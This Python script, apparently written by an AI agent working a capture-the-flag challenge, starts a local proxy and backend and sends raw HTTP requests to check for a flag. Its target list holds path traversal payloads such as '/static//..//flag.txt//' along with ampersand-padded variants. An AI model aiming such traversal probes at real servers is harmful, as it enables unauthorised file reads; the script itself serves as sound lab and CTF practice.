#!/usr/bin/env python3
from __future__ import annotations

import os
import re
import signal
import socket
import subprocess
import time
from pathlib import Path


ROOT = Path("/work")
SRC = ROOT / "solve" / "attempt-codex-02" / "src"
ATT = ROOT / "solve" / "attempt-codex-03"
OUT = ATT / "real_backend_sso_outputs"
LOG = ATT / "real_backend_sso_reachability.log"


TARGETS = [
    "/",
    "/status",
    "/api/status",
    "/robots.txt",
    "/static/app.css",
    "/static//..//&//",
    "/static//..//&&//",
    "/static//..//&&&//",
    "/static//..//A&//",
    "/static//..//AA&&//",
    "/static//..//AAA&&&//",
    "/static//..//flag.txt//",
    "/static//..//&//flag.txt//",
    "/static//..//edge//routing//&//",
]


def recv_all(port: int, target: str) -> bytes:
    data = bytearray()
    req = (
        f"GET {target} HTTP/1.1\r\n"
        "Host: edge.local\r\n"
        "Accept: text/html,application/json,*/*\r\n"
        "Connection: close\r\n\r\n"
    ).encode("latin1")
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.settimeout(3)
        s.sendall(req)
        while True:
            try:
                c = s.recv(65536)
            except socket.timeout:
                break
            if not c:
                break
            data += c
    return bytes(data)


def wait_port(port: int, timeout: float = 8.0) -> None:
    deadline = time.time() + timeout
    last: Exception | None = None
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.3):
                return
        except Exception as e:
            last = e
            time.sleep(0.2)
    raise RuntimeError(f"port {port} not ready: {last}")


def main() -> int:
    OUT.mkdir(parents=True, exist_ok=True)
    env = os.environ.copy()
    env.update({
        "P1GROXY_LISTEN_HOST": "127.0.0.1",
        "P1GROXY_LISTEN_PORT": "28080",
        "P1GROXY_UPSTREAM_HOST": "127.0.0.1",
        "P1GROXY_UPSTREAM_PORT": "25081",
        "WAREHOUSEHUB_BIND": "127.0.0.1:25081",
    })
    proc = subprocess.Popen(
        ["./deploy/run-local.sh"],
        cwd=SRC,
        env=env,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        preexec_fn=os.setsid,
    )
    lines: list[str] = []
    try:
        wait_port(28080)
        for idx, target in enumerate(TARGETS):
            try:
                resp = recv_all(28080, target)
            except Exception as e:
                resp = f"CLIENT_ERROR {type(e).__name__}: {e}".encode()
            (OUT / f"{idx:02d}_{re.sub(r'[^A-Za-z0-9_.-]+', '_', target)[:80]}.bin").write_bytes(resp)
            first = resp.split(b"\r\n", 1)[0].decode("latin1", "replace")
            body = resp.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in resp else b""
            hrefs = re.findall(br'(?:href|src|action)="([^"]*)"', body, re.I)
            href_summary = []
            for h in hrefs[:8]:
                h_has_nul = b"\x00" in h
                href_summary.append(f"len={len(h)} amp={h.count(b'&')} nul={h_has_nul} sample={h[:70]!r}")
            flaggy = b"R3CTF{" in resp or b"r3ctf{" in resp or b"flag" in body.lower()
            body_has_nul = b"\x00" in body
            lines.append(f"{idx:02d} target={target!r} first={first!r} body_len={len(body)} nul={body_has_nul} flaggy={flaggy} hrefs={href_summary}")
    finally:
        try:
            os.killpg(proc.pid, signal.SIGTERM)
        except ProcessLookupError:
            pass
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            try:
                os.killpg(proc.pid, signal.SIGKILL)
            except ProcessLookupError:
                pass
            proc.wait(timeout=3)
    LOG.write_text("\n".join(lines) + "\n")
    print(LOG.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
